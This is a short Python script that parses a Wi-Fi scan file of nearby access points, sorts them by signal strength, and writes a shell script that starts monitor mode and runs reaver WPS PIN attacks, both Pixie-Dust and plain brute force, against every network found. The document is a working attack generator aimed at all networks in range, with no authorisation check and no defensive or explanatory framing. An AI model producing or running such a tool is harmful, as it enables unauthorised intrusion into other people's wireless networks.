wifi_dict = {}

with open("out.txt", "r") as f:
    lines = f.readlines()


# skip header lines (first 2 lines)
for line in lines[2:]:
    parts = line.split()

    bssid = parts[0]
    ch = int(parts[1])
    dbm = int(parts[2])
    vendor = parts[5]
    essid = " ".join(parts[6:])  # in case ESSID has spaces

    wifi_dict[bssid] = {
        "channel": ch,
        "signal": dbm,
        "vendor": vendor,
        "essid": essid
    }

# sort by signal strength (higher = better, so reverse=True)
wifi_dict = dict(
    sorted(wifi_dict.items(), key=lambda x: x[1]["signal"], reverse=True)
)


code=''
for i in wifi_dict:
    code= code +"""
airmon-ng start wlan0mon
reaver -i wlan0mon -b """+i+""" -vv -K 1
"""

for i in wifi_dict:
    code= code +"""
airmon-ng start wlan0mon
reaver -i wlan0mon -b """+i+""" -vv
"""
for i in wifi_dict:
    print(i,":",wifi_dict[i])

with open("run.sh", "w") as f:
    f.write(code)